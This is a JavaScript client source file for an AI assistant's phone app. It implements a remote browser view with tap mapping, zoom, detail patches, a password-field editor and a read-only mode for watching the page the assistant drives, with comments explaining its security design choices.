  $("ss-font-dec").onclick = () => ssBumpFont(-1);
  $("ss-font-inc").onclick = () => ssBumpFont(1);
  ssApplyFont(ssFontRead());
  ssApplyRead();
  $("ss-read").onclick = () => {
    ssReadable = !ssReadable;
    try { localStorage.setItem(SS_READ_KEY, ssReadable ? "1" : "0"); } catch (_err) { /* still applies */ }
    ssApplyRead();
    // Re-render the current pane from scratch so segments switch colouring.
    if (ssView) ssShow(ssView.index, ssView.pane);
  };
  $("ss-whole").onclick = () => ssToggleWhole();
  $("ss-copy").onclick = () => ssCopy();
  $("ss-save").onclick = () => ssSave();
  const find = $("ss-find");
  find.oninput = () => ssSetFind(find.value.trim());
  find.onkeydown = (e) => {
    if (e.key === "Enter") { e.preventDefault(); ssFindGo(e.shiftKey ? -1 : 1); }
    if (e.key === "Escape") { e.preventDefault(); e.stopPropagation(); find.value = ""; ssSetFind(""); find.blur(); }
  };
  $("ss-find-prev").onclick = () => ssFindGo(-1);
  $("ss-find-next").onclick = () => ssFindGo(1);
  // A resize can rewrap the title/tools and change the overlay header's height,
  // so re-reserve it while the screen is open.
  if (typeof window !== "undefined" && window.addEventListener) {
    window.addEventListener("resize", () => { if (!box.hidden) ssFitChrome(); });
  }
}
ssWire();

// ---- the door by id ---------------------------------------------------------
// `ref` is the #202 string turn id, or empty for the chat's LAST turn — never a
// client-counted ordinal, because the first paint is bounded and a browser's
// fourth turn is not the log's fourth on a long chat ([FORK-ANCHOR]'s lesson).
// For a turn outside the bounded first paint and for a log written before
// cards existed, this is the only door.
function openExplain(ref) {
  if (!currentSession) return Promise.resolve();
  return ssOpenPending((signal) => fetchDossier(ref, signal), (doc) => ssOpenDoc(doc, undefined, undefined, ref));
}
// [STEP-SCREEN-END]

// ---- sheets --------------------------------------------------------------
function openSheet(id) {
  if (typeof railDocked === "function" && typeof closeSessionRail === "function"
      && typeof railIsOpen === "function" && !railDocked() && railIsOpen()) {
    closeSessionRail();
  }
  for (const sheet of document.querySelectorAll(".sheet")) sheet.hidden = true;
  $(id).hidden = false;
  $("backdrop").hidden = false;
}

// ---- mic / speech-recognition diagnostic (/mic) --------------------------
// A throwaway probe for whether webkitSpeechRecognition actually works in THIS
// runtime — crucially, when opened inside the installed PWA (standalone), where
// iOS has historically broken it. Shows support, the run context, live interim
// + final transcript, and every recognition event, with an en/pl language
// switch so both languages can be checked. Gates the Car Mode feature (#97).
const SpeechRec = window.SpeechRecognition || window.webkitSpeechRecognition;
let micRec = null;
let micLang = "en-US";
let micListening = false;

function micLogLine(msg) {
  const log = $("mic-log");
  const t = new Date().toLocaleTimeString([], { hour12: false }) +
    "." + String(Date.now() % 1000).padStart(3, "0");
  log.textContent += `${t}  ${msg}\n`;
  log.scrollTop = log.scrollHeight;
}

function micContext() {
  const standalone = window.matchMedia("(display-mode: standalone)").matches ||
    window.navigator.standalone === true;
  const support = SpeechRec
    ? '<span class="ok">SpeechRecognition: supported</span>'
    : '<span class="bad">SpeechRecognition: NOT available</span>';
  const ctx = standalone
    ? '<span class="ok">running in: installed PWA (standalone)</span>'
    : "running in: browser tab";
  $("mic-support").innerHTML = `${support}<br>${ctx}`;
}

// ---- remote browser view -------------------------------------------------
// The Mac runs headless, so the on-screen login window is unreachable in
// practice. This drives aish's OWN browser from the PWA: a frame arrives, a
// tap becomes a click at the same coordinates, and the next frame comes back.
//
// PIXELS, NOT A PROXY, and that is a security property as much as a rendering
// one: the site's HTML never enters this document, so nothing it contains can
// script this page or reach the session token. The <img> is the entire
// attack surface.
//
// Nothing typed here is logged anywhere — the owner puts real passwords
// through it.
let bvFrame = { width: 1024, height: 1400 };
let bvBusy = false;

// [BROWSER-VIEW-ZOOM-START]
// Zoom exists for one job: hitting a small field — a password box on a phone —
// accurately. So a drag PANS and never dismisses (unlike the photo lightbox,
// where drag-down closes), and a press that did not move is still a click on
// the page. The frame is captured at 2x, so zooming in stays sharp rather
// than showing an enlarged blur.
const BV_MAX_ZOOM = 4;
const BV_TAP_SLOP = 8;           // px of movement still counted as a tap
// Press and HOLD, then drag: iOS's own drag-and-drop gesture. A plain swipe
// already scrolls (or pans, zoomed in), so a drag on the PAGE — a slider, a
// drag-the-piece check — needs a gesture of its own, and holding still first
// is the one a phone user already knows means "pick this up".
const BV_GRAB_MS = 400;
// A tap waits this long to see whether it is half of a double-tap. The old
// code sent the click immediately, arguing a 300ms wait "would make the view
// feel broken" and a stray click "costs a frame, not data". Both halves were
// wrong here: the round trip is already 1-3s so 300ms is imperceptible, and a
// stray click follows links, toggles controls and focuses fields — page state
// that costs a round trip to discover and may be unrecoverable mid-login. It
// is also what made double-tap-to-zoom useless: the first tap clicked the
// page, so the page changed under the zoom.
// 300ms is the platform's own number — mobile browsers used exactly this delay
// because the viewport was double-tap-zoomable. This is a zoomable viewport.
const BV_DOUBLE_TAP_MS = 300;
let bvTapTimer = null;
let bvZoom = { scale: 1, x: 0, y: 0 };
const bvPointers = new Map();
let bvDragFrom = null;           // {x, y, zoom, moved} while one finger is down
let bvPinchFrom = null;          // {dist, scale} while two are
let bvLastTapAt = 0;

/** The finger held still long enough: from here on it is carrying something
 *  across the page, and every point it passes is recorded in PAGE pixels with
 *  the time it got there, so the replay moves at his pace. */
function bvGrab() {
  const drag = bvDragFrom;
  if (!drag || drag.moved > BV_TAP_SLOP || bvPointers.size !== 1) return;
  const point = browserViewPoint($("bv-frame"), drag.x, drag.y);
  if (!point) return;
  drag.grab = { t0: performance.now(), path: [[point.x, point.y, 0]] };
  bvMarkGrab(drag.x, drag.y);
  $("bv-status").textContent = "dragging — let go where it belongs";
}

function bvGrabPoint(grab, clientX, clientY) {
  const point = browserViewPoint($("bv-frame"), clientX, clientY);
  if (!point) return;   // off the page: nothing to aim at there
  grab.path.push([point.x, point.y, Math.round(performance.now() - grab.t0)]);
}

/** The marker FOLLOWS the finger while it carries something — the page itself
 *  only moves when the frame after the release arrives. */
function bvMarkGrab(clientX, clientY) {
  const mark = $("bv-tap");
  if (!mark) return;
  const stage = $("bv-frame").parentElement.getBoundingClientRect();
  mark.classList.remove("ping");
  mark.classList.add("grab");
  mark.style.left = `${clientX - stage.left}px`;
  mark.style.top = `${clientY - stage.top}px`;
  mark.hidden = false;
}

function bvDropGrab() {
  const mark = $("bv-tap");
  if (mark) { mark.classList.remove("grab"); mark.hidden = true; }
}

/** A drag that ends WITHOUT being sent must not leave the status claiming one. */
function bvAbandonGrab() {
  bvDropGrab();
  $("bv-status").textContent = "drag cancelled — nothing was sent";
}

/** Keep the picture over the stage: at 1x it is centred and immovable, and
 *  zoomed in it can never be panned so far that the page is off screen. The
 *  ONE writer of the transform clamps, so an out-of-bounds pan is unwritable
 *  rather than merely unwritten. */
function bvClamp(zoom, stage) {
  const scale = Math.max(1, Math.min(BV_MAX_ZOOM, zoom.scale));
  const slackX = Math.max(0, (stage.width * scale - stage.width) / 2);
  const slackY = Math.max(0, (stage.height * scale - stage.height) / 2);
  return {
    scale,
    x: Math.max(-slackX, Math.min(slackX, zoom.x)),
    y: Math.max(-slackY, Math.min(slackY, zoom.y)),
  };
}

function bvPaint(settle) {
  const img = $("bv-frame");
  const stage = img.parentElement.getBoundingClientRect();
  bvZoom = bvClamp(bvZoom, { width: stage.width, height: stage.height });
  img.classList.toggle("settling", !!settle);
  // translate BEFORE scale: the transform is read back through the element's
  // bounding box by [BROWSER-VIEW-COORDS-START], which needs a uniform scale
  // it can invert.
  img.style.transform =
    `translate(${bvZoom.x}px, ${bvZoom.y}px) scale(${bvZoom.scale})`;
  bvShowZoom();
  bvPaintDetail();   // rides the same transform, so it moves with the picture
  // The outline is positioned from the image's CURRENT geometry, so it has to
  // be redrawn whenever that geometry moves. Painting it only when a frame
  // arrived left it pinned to where the field used to be the moment anything
  // was zoomed or panned — which is exactly when an outline matters most,
  // because zoom is what you reach for to hit a small field.
  bvPaintFocus(bvFocusRect);
}

/** Announce the zoom level WITHOUT inventing a control.
 *
 *  The old "1:1" button merged the two: he read a badge sitting on the content
 *  as a status readout and never pressed it. In this category they are never
 *  the same element — a readout is transient and untappable (a PDF viewer's
 *  fading "150%"), a control is a labelled verb in the chrome. Double-tap is
 *  the reset, which is the convention and exactly what he asked for. */
let bvZoomPillTimer = null;
function bvShowZoom() {
  const pill = $("bv-zoom");
  if (!pill) return;
  if (bvZoom.scale === 1) { pill.hidden = true; return; }
  pill.textContent = `${bvZoom.scale.toFixed(1)}×`;
  pill.hidden = false;
  clearTimeout(bvZoomPillTimer);
  bvZoomPillTimer = setTimeout(() => { pill.hidden = true; }, 900);
}

/** A dot where the tap landed, painted at once. The click itself is 300ms +
 *  a round trip away, and it also shows WHERE the tap mapped — which is the
 *  aiming problem zoom exists for. */
function bvMarkTap(clientX, clientY) {
  const mark = $("bv-tap");
  const stage = $("bv-frame").parentElement.getBoundingClientRect();
  if (!mark) return;
  mark.style.left = `${clientX - stage.left}px`;
  mark.style.top = `${clientY - stage.top}px`;
  mark.hidden = false;
  mark.classList.remove("ping", "grab");
  void mark.offsetWidth;               // restart the animation
  mark.classList.add("ping");
}

function bvZoomAt(scale, clientX, clientY) {
  // Zoom about the point under the finger, so the thing being aimed at stays
  // put instead of sliding out from under it.
  const img = $("bv-frame");
  const box = img.getBoundingClientRect();
  const cx = clientX - (box.left + box.width / 2);
  const cy = clientY - (box.top + box.height / 2);
  const factor = scale / bvZoom.scale;
  bvZoom = {
    scale,
    x: bvZoom.x - cx * (factor - 1),
    y: bvZoom.y - cy * (factor - 1),
  };
  bvPaint(true);
}

/** Screen pixels -> page pixels. The frame is drawn `contain`-fitted, so a
 *  finger travelling 100px across a shrunken frame is more than 100px of page.
 *  Same geometry the tap mapper inverts, so a swipe moves what it looks like
 *  it moves. */
function bvPageScale() {
  const box = $("bv-frame").getBoundingClientRect();
  const scale = Math.min(box.width / bvFrame.width, box.height / bvFrame.height);
  return scale > 0 ? 1 / scale : 1;
}

function bvResetZoom() {
  bvZoom = { scale: 1, x: 0, y: 0 };
  bvClearDetail();   // back to fit: the frame's own pixels are enough again
  bvPaint(true);
}
// [BROWSER-VIEW-ZOOM-END]

// [BROWSER-VIEW-DETAIL-START]
// A frame is an OVERVIEW, and it is sharp only up to `zoom == its density`.
// Past that the phone is magnifying a JPEG, which is what the owner met at 2.5x
// and above. No density fixes it: zoom goes to 4x, so serving it from the frame
// would mean a 1.3 MB capture on every glance and scroll to serve the one
// moment he stops and reads. So the deep end is fetched for the rectangle he is
// actually looking at, and that gets CHEAPER the further in he goes — the
// region shrinks as fast as the scale grows, so a patch is always about one
// screenful (90 KB at 4x). Detail is O(screen); density is O(page).
//
// A trip is still a trip, so it is spent only when he has STOPPED moving, only
// when the frame genuinely cannot show what he is asking for, and never twice
// for ground already covered.
const BV_DETAIL_SETTLE_MS = 260;   // a gesture is over, not merely paused
const BV_DETAIL_MARGIN = 1.15;     // how far past the frame's own density is worth a trip
const BV_DETAIL_PAD = 1.25;        // capture wider than the screen so small pans stay sharp
let bvDetail = null;               // {x, y, w, h, scale} of the patch on screen
let bvDetailTimer = null;
let bvFrameSeq = 0;                // bumped by every frame: a patch older than it is stale

/** The page rectangle currently on screen, in the CSS pixels a tap maps into.
 *
 *  Read from the LIVE geometry rather than from `bvZoom`, for the same reason
 *  `browserViewPoint` does: the browser has already applied the transform, so
 *  inverting one uniform scale cannot drift out of step with it. Clamped to the
 *  page rather than refused at the edges — a rounding error should cost a few
 *  pixels of coverage, not the capture. */
function bvVisiblePageRect() {
  const img = $("bv-frame");
  if (!img || !bvFrame.width || !bvFrame.height) return null;
  const stage = img.parentElement.getBoundingClientRect();
  const box = img.getBoundingClientRect();       // transform already applied
  const shown = Math.min(box.width / bvFrame.width, box.height / bvFrame.height);
  if (!(shown > 0)) return null;
  const originX = box.left + (box.width - bvFrame.width * shown) / 2;
  const originY = box.top + (box.height - bvFrame.height * shown) / 2;
  const x0 = Math.max(0, (stage.left - originX) / shown);
  const y0 = Math.max(0, (stage.top - originY) / shown);
  const x1 = Math.min(bvFrame.width, (stage.right - originX) / shown);
  const y1 = Math.min(bvFrame.height, (stage.bottom - originY) / shown);
  if (x1 <= x0 || y1 <= y0) return null;
  // `shown` is screen CSS px per page CSS px; the SCREEN's own pixels are what
  // decide how much resolution is worth having.
  return { x: x0, y: y0, w: x1 - x0, h: y1 - y0,
           need: shown * (window.devicePixelRatio || 1) };
}

/** How many image pixels the frame carries per page CSS pixel — read off the
 *  picture itself, so the client never holds a copy of the server's density
 *  that could fall out of step with it. */
function bvFrameDensity() {
  const img = $("bv-frame");
  if (!img || !img.naturalWidth || !bvFrame.width) return 0;
  return img.naturalWidth / bvFrame.width;
}

function bvDetailCovers(rect) {
  const d = bvDetail;
  return !!d && rect.x >= d.x && rect.y >= d.y &&
    rect.x + rect.w <= d.x + d.w && rect.y + rect.h <= d.y + d.h &&
    rect.need <= d.scale * 1.05;
}

/** Drop the patch. Anything that could have changed the page calls this: a
 *  sharp rectangle of a page that has moved on is worse than a blurry one of
 *  the page in front of him, because it looks authoritative. */
function bvClearDetail() {
  bvDetail = null;
  clearTimeout(bvDetailTimer);
  const layer = $("bv-detail-layer");
  if (layer) layer.hidden = true;
}

function bvScheduleDetail() {
  clearTimeout(bvDetailTimer);
  bvDetailTimer = setTimeout(bvRequestDetail, BV_DETAIL_SETTLE_MS);
}

function bvRequestDetail() {
  // The SECOND of the two callers of `bvMayTouchPage`, and the reason the rule
  // is a function rather than a line inside `bvSend`: this one deliberately
  // bypasses that guard (below), so it would have bypassed the read-only rule
  // with it. A watch frame is captured at the browse context's own density
  // (1x, docs/browser.md) and there is no clip-recapture for it, so there is
  // nothing to sharpen here besides.
  if ($("browser-sheet").hidden || !bvOpen || !bvMayTouchPage()) return;
  const rect = bvVisiblePageRect();
  const density = bvFrameDensity();
  if (!rect || !density) return;
  // The frame can already show this. Zooming within what it carries is what
  // "zoom is free" means, and spending a round trip on it would make the view
  // chattier than the picture is better.
  if (rect.need <= density * BV_DETAIL_MARGIN) { bvClearDetail(); return; }
  if (bvDetailCovers(rect)) return;
  const padW = Math.min(bvFrame.width, rect.w * BV_DETAIL_PAD);
  const padH = Math.min(bvFrame.height, rect.h * BV_DETAIL_PAD);
  const want = {
    x: Math.round(Math.max(0, Math.min(bvFrame.width - padW,
                                       rect.x - (padW - rect.w) / 2))),
    y: Math.round(Math.max(0, Math.min(bvFrame.height - padH,
                                       rect.y - (padH - rect.h) / 2))),
    w: Math.round(padW), h: Math.round(padH),
    scale: Math.round(rect.need * 100) / 100,
  };
  // NOT through bvSend: that guard exists so FRAMES stay ordered, and a patch
  // is neither an interaction nor a thing the page can be changed by. Putting
  // it behind the guard would make a sharpening swallow the next tap. Ordering
  // is handled instead by the token — a patch that arrives after the page has
  // moved on is dropped rather than painted.
  send({ type: "browser_view", action: "detail", token: bvFrameSeq, ...want });
}

/** Lay the patch over the frame in PAGE coordinates.
 *
 *  Positions are computed in the layer's own UNTRANSFORMED box, and the layer
 *  then carries the frame's transform — so zoom and pan move both by exactly
 *  the same amount and the patch can never drift off the thing it sharpens. */
function bvPaintDetail() {
  const layer = $("bv-detail-layer");
  const patch = $("bv-detail");
  if (!layer || !patch) return;
  if (!bvDetail || !patch.src) { layer.hidden = true; return; }
  const stage = $("bv-frame").parentElement.getBoundingClientRect();
  const fit = Math.min(stage.width / bvFrame.width, stage.height / bvFrame.height);
  if (!(fit > 0)) { layer.hidden = true; return; }
  const originX = (stage.width - bvFrame.width * fit) / 2;
  const originY = (stage.height - bvFrame.height * fit) / 2;
  patch.style.left = `${originX + bvDetail.x * fit}px`;
  patch.style.top = `${originY + bvDetail.y * fit}px`;
  patch.style.width = `${bvDetail.w * fit}px`;
  patch.style.height = `${bvDetail.h * fit}px`;
  layer.style.transform = $("bv-frame").style.transform;
  layer.hidden = false;
}

function bvOnDetail(event) {
  // Stale: a frame arrived while this was in flight, so it sharpens a page that
  // is no longer on screen.
  if (event.token !== bvFrameSeq) return;
  // The scale the SERVER captured at, not the one this asked for: the request
  // is clamped there, and believing the request would leave a patch claiming a
  // sharpness it does not have — after which no further trip is ever made.
  bvDetail = { x: event.x, y: event.y, w: event.w, h: event.h, scale: event.scale };
  const patch = $("bv-detail");
  patch.onload = bvPaintDetail;
  patch.src = `data:image/jpeg;base64,${event.jpeg}`;
}
// [BROWSER-VIEW-DETAIL-END]

// [BROWSER-VIEW-COORDS-START]
function browserViewPoint(img, clientX, clientY) {
  // The frame is letterboxed by `object-fit: contain`, so the rendered image
  // is not the element: mapping a tap against the ELEMENT box would be off by
  // the letterbox margin, and every click would land slightly wrong — worst
  // exactly where it matters, on a small login field.
  const box = img.getBoundingClientRect();
  const scale = Math.min(box.width / bvFrame.width, box.height / bvFrame.height);
  const shownW = bvFrame.width * scale;
  const shownH = bvFrame.height * scale;
  const originX = box.left + (box.width - shownW) / 2;
  const originY = box.top + (box.height - shownH) / 2;
  const x = (clientX - originX) / scale;
  const y = (clientY - originY) / scale;
  if (x < 0 || y < 0 || x > bvFrame.width || y > bvFrame.height) return null;
  return { x: Math.round(x), y: Math.round(y) };
}
// [BROWSER-VIEW-COORDS-END]

let bvOpen = false;   // is a remote browser actually running on the Mac?
let bvFocusRect = null;  // the focused field, in FRAME coords, from the last frame
let bvLastNav = -1;      // documents loaded; a change means a new page
let bvBusyTimer = null;

// [BROWSER-VIEW-END-START]
/** End the remote browser if one is running. Called from EVERY route that
 *  hides the sheet, not just the Close button.
 *
 *  A sheet can be dismissed four ways — the button, the ✕, the backdrop, and a
 *  swipe down the grabber — and only the button used to tell the server. The
 *  other three left a browser open on a machine nobody is sitting at, and
 *  because a read refuses while the owner is driving the view, a stray swipe
 *  meant aish could not read ANY page until the 15-minute idle cap expired. */
function bvEndIfOpen() {
  restoreConsoleFocus(); // a browser opened over the console hands typing back
  bvEndWatch();          // ...and a watch dies with the sheet it was shown in
  if (!bvOpen) return;
  bvOpen = false;
  bvIdle();
  bvClearDetail();
  send({ type: "browser_view", action: "close" });
}
// [BROWSER-VIEW-END-END]

// [BROWSER-WATCH-START]
// Watch mode: the same sheet, pointed at the page THIS CHAT is driving, and
// read-only (#289 slice 2). The owner asked for it in one sentence — "I
// actually want to see what it does" — and until now the only account of what
// aish did on a page was a developer's own Chrome.
//
// **`bvWatch` is what makes the sheet read-only, so it has ONE owner.** Set by
// `openWatchView`, cleared by `bvEndWatch`, and read by `bvMayTouchPage` —
// which is the whole of the rule. A stray writer here does not make the sheet
// look wrong; it makes a tap reach the page the model is standing on, which
// costs the model its own gate (see below).
//
// **Why read-only, since it is only a tap.** Every gate decision downstream is
// made against the page as the MODEL was shown it: the submit card's form
// values, the control classification, the act-time re-resolution fence. A
// human scrolling changes the reachable set; a resize crosses a responsive
// breakpoint and control names change. The act-time fence would then correctly
// refuse each act and the flow becomes a refusal storm that reads as the model
// flailing. Temporal separation is the only fix — stepping in is a later slice
// with an approval of its own, and nothing here may anticipate it.
//
// **Nothing aish says is ever rendered inside the frame.** The frame is an
// `<img>` of the site's own document and every word this mode writes goes to
// `#bv-status`, outside it. Structural today, and stated because the residual
// attack is the page painting "aish says: enter your card here" in pixels —
// the answer to which is that nothing in aish's voice is ever composited in.
//
// **And watching relaxes nothing.** #295 P2: no control's safety argument may
// contain "the owner will see it", and a live window is exactly the thing that
// makes that argument tempting. A view is not a control.
let bvWatch = "";   // the chat whose page this sheet WATCHES; "" while driving

/** May the sheet send something that touches the remote page?
 *
 *  The one rule, in one place, with two callers — `bvSend` (every interaction:
 *  click, scroll, goto, back, refresh, resize, the field editor) and
 *  `bvRequestDetail` (which deliberately bypasses `bvSend`). `resize` is worth
 *  naming: in watch mode it does not exist, because a resize would re-lay-out
 *  the page under the model. */
function bvMayTouchPage() { return bvWatch === ""; }

/** What each `idle` reason says, in the owner's terms rather than the code's.
 *  Four closed reasons, matching `browser.WATCH_*` — a free-text reason would
 *  drift between the two ends, the same way `FRAME_ABSENT` would. */
const WATCH_IDLE = {
  "no-page": "aish is not on a page in this chat right now",
  hands: "your own browser has the browser — aish's page here was closed",
  "browser-off": "the browser is switched off",
  failed: "could not get a picture of the page",
};

function openWatchView() {
  if (!currentSession) { showToast("open a chat first"); return; }
  // The owner's own browser and a watch are the same sheet in two modes, so
  // entering one leaves the other. `/browser` outranks — it takes the whole
  // Chrome — and `openBrowserView` ends the watch from its own side.
  bvEndIfOpen();
  bvWatch = currentSession;
  bvProfile = "";
  openSheet("browser-sheet");
  $("browser-sheet").classList.add("bv-watching");
  $("bv-frame").removeAttribute("src");
  bvFocusRect = null;   // the driving view's outline belongs to a page nobody is on
  bvResetZoom();
  $("bv-url").value = "";
  $("bv-url").readOnly = true;   // an address to READ; typing one would navigate
  $("bv-empty").hidden = true;
  $("bv-status").textContent = "Watching aish\u2019s tab (read-only) \u2014 tap Take over to drive or solve 2FA";
  send({ type: "browser_watch", action: "start" });
}

/** Stop watching. Idempotent, and safe when no watch was running — it hangs
 *  off `bvEndIfOpen`, the one funnel every sheet dismissal already goes
 *  through, for the reason that region records: a sheet can be dismissed four
 *  ways and only the button ever told the server. */
function bvEndWatch() {
  if (!bvWatch) return;
  bvWatch = "";
  $("browser-sheet").classList.remove("bv-watching");
  $("bv-url").readOnly = false;
  send({ type: "browser_watch", action: "stop" });
}

function takeoverWatchTab() {
  const watchedUrl = ($("bv-url").value || "").trim();
  bvEndWatch();
  openBrowserView(watchedUrl, "", true);
}

function onBrowserWatch(event) {
  // The session firewall already dropped a frame belonging to another chat;
  // this is the other half — a frame arriving after the sheet was closed, or
  // after it was switched to driving, paints nothing.
  if (!bvWatch || $("browser-sheet").hidden) return;
  if (event.action === "idle") {
    $("bv-frame").removeAttribute("src");
    $("bv-status").textContent = WATCH_IDLE[event.reason] || "no picture";
    return;
  }
  if (event.action !== "frame") return;
  $("bv-frame").src = `data:image/jpeg;base64,${event.jpeg}`;
  $("bv-url").value = event.url || "";
  // Set as TEXT, and outside the picture: the title is the site's own words.
  $("bv-status").textContent = event.title || event.url || "";
}
// [BROWSER-WATCH-END]

function bvIdle() {
  bvBusy = false;
  clearTimeout(bvBusyTimer);
  $("bv-busy").hidden = true;
}

function bvSend(message) {
  if (!bvMayTouchPage()) return false; // watch mode is READ-ONLY ([BROWSER-WATCH])
  if (bvBusy) return false;           // one interaction in flight: frames must stay ordered
  bvBusy = true;
  $("bv-busy").hidden = false;
  // Spread, not Object.assign: the ownership lint finds bare sends by reading
  // the literal `send({ type: "..."`, so building the message dynamically hid
  // this one from the audit entirely rather than declaring it.
  const sent = send({ type: "browser_view", ...message });
  if (!sent) { bvIdle(); return false; }
  // A reply is the only thing that clears the spinner, so a socket that dies
  // mid-interaction would park it forever and the sheet would look wedged with
  // nothing to tap. On a phone reaching a home server, a dropped socket is
  // ordinary weather, not an edge case.
  clearTimeout(bvBusyTimer);
  bvBusyTimer = setTimeout(() => {
    if (!bvBusy) return;
    bvIdle();
    $("bv-status").textContent = "no answer — tap again";
  }, 60000);
  return sent;
}

function onBrowserView(event) {
  if (event.action === "detail") { bvOnDetail(event); return; }
  bvIdle();
  if (event.action === "error") {
    $("bv-status").textContent = `error: ${event.error}`;
    return;
  }
  if (event.action === "recent") { bvRenderRecent(event.items || []); return; }
  if (event.action === "recorded") {
    const hosts = (event.hosts || []).join(", ");
    showToast(hosts ? `signed in: ${hosts}` : "nothing recorded");
    return;
  }
  if (event.action === "closed") {
    bvOpen = false;
    closeSheets();
    // Nothing is ASKED. Whether he is signed in stopped being a fact anybody
    // asserts the moment aish started reading it off the page: a page that has
    // stopped asking for a password, after one went in, is a sign-in — and
    // that is what the server hands back here. Three versions of this question
    // were wrong before it went (inferred from a visit, inferred from a close,
    // then offered as the whole browsing history under one batch yes), and a
    // fourth version of a question nobody can answer reliably was not the fix.
    const hosts = event.hosts || [];
    showToast(
      hosts.length
        ? `browser closed \u2014 signed in to ${hosts.join(", ")}`
        : "browser closed",
    );
    return;
  }
  bvOpen = true;    // a frame means a browser is running on the Mac
  // A new picture of the page: whatever was sharpened may no longer be there,
  // and any patch still in flight was aimed at the old one.
  bvFrameSeq += 1;
  bvClearDetail();
  bvFrame = { width: event.width, height: event.height };
  $("bv-frame").src = `data:image/jpeg;base64,${event.jpeg}`;
  // A goto that threw navigated NOWHERE, so the frame is a white about:blank.
  // Showing it with an empty address bar and no word of explanation is what
  // made the view look broken; keep the typed URL and say what happened.
  if (event.error) {
    $("bv-status").textContent = bvLabel(event.error);
  } else {
    $("bv-url").value = event.url || "";
    $("bv-status").textContent = bvLabel(event.title || event.url || "");
  }
  // --- a NEW DOCUMENT resets the zoom ------------------------------------
  // Counted server-side from real navigations, NOT inferred from the URL
  // changing: a logout that lands on a similar address, an SPA route change
  // and a plain reload all replace the document while the URL may look the
  // same — which is why the zoom survived a Google logout.
  if (typeof event.nav === "number" && event.nav !== bvLastNav) {
    if (bvLastNav !== -1) bvZoom = { scale: 1, x: 0, y: 0 };
    bvLastNav = event.nav;
  }
  // The server sends the view's recent refusals with EVERY frame, so this is
  // a plain mirror — not cleared on navigation, because a failed login's own
  // redirect is a navigation and would erase the line that explains it.
  bvShowFailures(event.failures || [], event.console || []);
  $("bv-empty").hidden = true;
  // A password went into this host and the page then moved — which is what a
  // successful sign-in looks like from out here. Ask NOW, naming the site,
  // rather than at the end of the session where two logins are one question.
  // Saved, not asked: the checkbox was the question and he already answered
  // it. This is the receipt, with the one-tap way back out.
  if (event.saved) bvSavedSignin(event.saved);
  // Opening his own browser relaunches the whole Chrome and takes every chat's
  // page with it (#289). Saying so beats a chat quietly discovering, a minute
  // later, that the page it was mid-flow on is gone — a toast, because it is
  // news about somewhere else and there is nothing to decide about it.
  if (event.closed_pages) {
    showToast(
      event.closed_pages === 1
        ? "closed the page aish was on in 1 chat"
        : `closed the pages aish was on in ${event.closed_pages} chats`,
    );
  }
  bvFocusRect = event.focus || null;
  bvPaint(false);   // re-clamp AND redraw the outline for the new geometry
  if (event.focus && event.focus.tapped && event.focus.editable) bvOpenEditor(event.focus);
  else if (event.focus && event.focus.tapped && event.focus.options) bvOpenPicker(event.focus);
}

// [BROWSER-VIEW-FAILURES-START]
/** What the site answered with an error, as the site said it. Rendered as
 *  TEXT only: every byte of `said` is the site's, and none of it may become
 *  markup in aish's own origin. */
function bvShowFailures(failures, consoleLines = []) {
  const box = $("bv-failures");
  if (!box) return;
  box.replaceChildren();
  for (const f of failures) {
    const line = document.createElement("div");
    line.className = "bv-failure";
    const head = `${f.method} ${f.where} → ${f.status}` +
      (f.sent ? ` · sent ${f.sent}` : "") +
      (f.headers ? ` · headers ${f.headers}` : "");
    line.textContent = f.said ? `${head} · ${f.said}` : `${head} · (no reply text)`;
    box.appendChild(line);
  }
  for (const text of consoleLines) {
    const line = document.createElement("div");
    line.className = "bv-failure";
    line.textContent = `console ${text}`;
    box.appendChild(line);
  }
  box.hidden = failures.length === 0 && consoleLines.length === 0;
}
// [BROWSER-VIEW-FAILURES-END]

// [BROWSER-VIEW-EDIT-START]
// Tapping a field opens an editor, because that is what a phone does
// everywhere else. The old design was a text bar living permanently in the
// sheet: it gave no sign which field was focused, offered no way to CORRECT a
// value (it only appended keystrokes), had no clear, and — measured — slid
// under the fold the instant the keyboard it fed opened.
//
// It opens only when the tap landed ON the field. Focus also moves as a side
// effect (pages autofocus their first input; dismissing a cookie banner can
// leave focus in one), and popping an editor then would rebuild the very
// surprise this replaces. The server decides that and sends `tapped`.
let bvEditing = null;   // the focus info being edited

function bvOpenEditor(focus) {
  bvEditing = focus;
  $("bv-edit").hidden = false;
  const secret = focus.kind === "password";
  const input = $("bv-edit-input");
  $("bv-edit-label").textContent = focus.label || (secret ? "Password" : "Field");
  // Inherit the REMOTE field's type, so the phone keyboard is the right
  // keyboard: an email field gets @ and no autocapitalise, a tel field gets
  // the number pad. Typing an email on an alphabetic keyboard with
  // autocapitalise on is its own small misery.
  const KEYBOARDS = {
    email: ["email", "email"], tel: ["tel", "tel"], url: ["url", "url"],
    number: ["text", "decimal"], search: ["search", "search"],
  };
  const [type, mode] = secret ? ["password", "text"]
                              : (KEYBOARDS[focus.type] || ["text", "text"]);
  input.type = type;
  input.inputMode = mode;
  input.autocapitalize = (focus.type === "email" || focus.type === "url") ? "off" : "sentences";
  // A password NEVER arrives pre-filled — the server refuses to read it, so
  // there is nothing to show and nothing was transmitted.
  input.value = secret ? "" : (focus.value || "");
  $("bv-edit-eye").hidden = !secret;
  $("bv-edit-eye").classList.remove("revealed");
  // The remember checkbox belongs to a password field and nothing else. It is
  // reset every time it opens: consent is given for THIS sign-in, and a box
  // left ticked from an hour ago is not consent.
  $("bv-edit-remember").hidden = !secret;
  $("bv-edit-remember-box").checked = false;
  $("bv-edit-note").textContent = secret ? "hidden — typing replaces it" : "";
  input.focus();
  input.setSelectionRange(input.value.length, input.value.length);
  // The editor row takes ~83px OUT of the stage, and everything drawn over the
  // picture is positioned from the stage's box: the focus outline, the zoom
  // clamp, the sharpened patch. Without this they stay where they were before
  // the row appeared — pinned beside the field they are pointing at, which is
  // exactly when an outline matters.
  bvPaint(false);
}


/** Receipt for a stored sign-in. NOT a question — the checkbox was the
 * question and he already answered it.
 *
 * A plain toast rather than an Undo button, deliberately: the way back already
 * exists as `/browser forget <host>`, shared by the CLI and here, and an
 * action slot on the toast would be a new widget standing in for a door that
 * is already open — which is the mistake this file's rules name first. The
 * wording also does not offer to undo the SESSION he just established: that
 * one is the site's, and ending it is his to do there. */
function bvSavedSignin(origin) {
  const host = origin.replace(/^https?:\/\//, "");
  showToast(`saved your ${host} sign-in — /browser forget ${host} deletes it`);
}

function bvCloseEditor() {
  // Cleared on the way out: this input holds passwords, and a value left in a
  // DOM node outlives the dialog.
  $("bv-edit-input").value = "";
  $("bv-edit-input").type = "text";
